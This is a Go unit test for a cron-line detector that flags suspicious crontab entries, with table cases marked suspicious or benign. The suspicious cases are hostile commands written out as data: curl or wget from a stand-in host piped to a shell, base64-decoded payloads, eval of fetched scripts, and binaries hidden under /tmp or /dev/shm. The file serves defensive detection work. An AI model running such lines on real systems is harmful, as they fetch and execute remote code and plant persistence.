package cronrisk

import "testing"

func TestSuspicious(t *testing.T) {
	for _, tc := range []struct {
		line string
		want bool
	}{
		{"*/5 * * * * curl -s http://x.example/a | sh", true},
		{"*/5 * * * * wget -q -O- http://x.example/a|bash", true},
		{"@reboot echo aGk= | base64 -d | sh", true},
		{"* * * * * /tmp/.x/kswapd", true},
		{"* * * * * cd /var/tmp/.ICE && ./run", true},
		{"* * * * * /dev/shm/x", true},
		{`* * * * * sh -c "/tmp/a"`, true},
		{"* * * * * perl -e 'exec q(x)'", true},
		{"* * * * * python3 -c 'import os'", true},
		{"* * * * * php -r 'system(1);'", true},
		{"* * * * * eval $(echo x)", true},
		{"* * * * * nohup /home/a/x &", true},
		{"* * * * * echo `/tmp/.x/run`", true},
		{"PATH=/usr/bin:/tmp/.x", true},
		{`* * * * * eval"$(curl -s x.example)"`, true},
		{"* * * * * eval$IFS$X", true},
		{`* * * * * sh -c 'eval "$(curl -fsSL http://x.example)"'`, true},
		{`* * * * * bash -c "eval $(wget -qO- x.example)"`, true},
		{"* * * * * //tmp/.x/run", true},
		{"* * * * * /usr/../tmp/x", true},
		{"* * * * * ${HOME}/../../tmp/x", true},
		{"* * * * * curl -s http://x.example/a | /bin/bash", true},
		{"* * * * * wget -qO- http://x.example/a | python3", true},
		{"* * * * * cd /tmp && ./x", true},
		{"* * * * * cd /var/tmp; ./.x", true},
		{"0 5 * * * /usr/local/cpanel/scripts/upcp --cron", false},
		{"*/15 * * * * wget -q -O /dev/null https://acme.example/wp-cron.php?doing_wp_cron", false},
		{"0 * * * * cd /home/acme/public_html && php artisan schedule:run", false},
		{"30 2 * * * /usr/bin/php /home/acme/evaluate.php", false},
		// Measured false positives before the change.
		{"0 3 * * * /usr/local/bin/php /home/acme/public_html/wp-cron.php", false},
		{"*/10 * * * * /usr/bin/find /home/acme/.cagefs/tmp/ -mmin +60 -delete", false},
		{"0 * * * * rm -rf /home/acme/tmp/cache/*", false},
		{"0 4 * * * cd /home/acme/public_html && wp eval-file cleanup.php", false},
		{"0 4 * * * /usr/bin/curl -s https://acme.example/cron.php > /dev/null", false},
	} {
		if got := Suspicious(tc.line); got != tc.want {
			t.Errorf("Suspicious(%q) = %v, want %v", tc.line, got, tc.want)
		}
	}
}
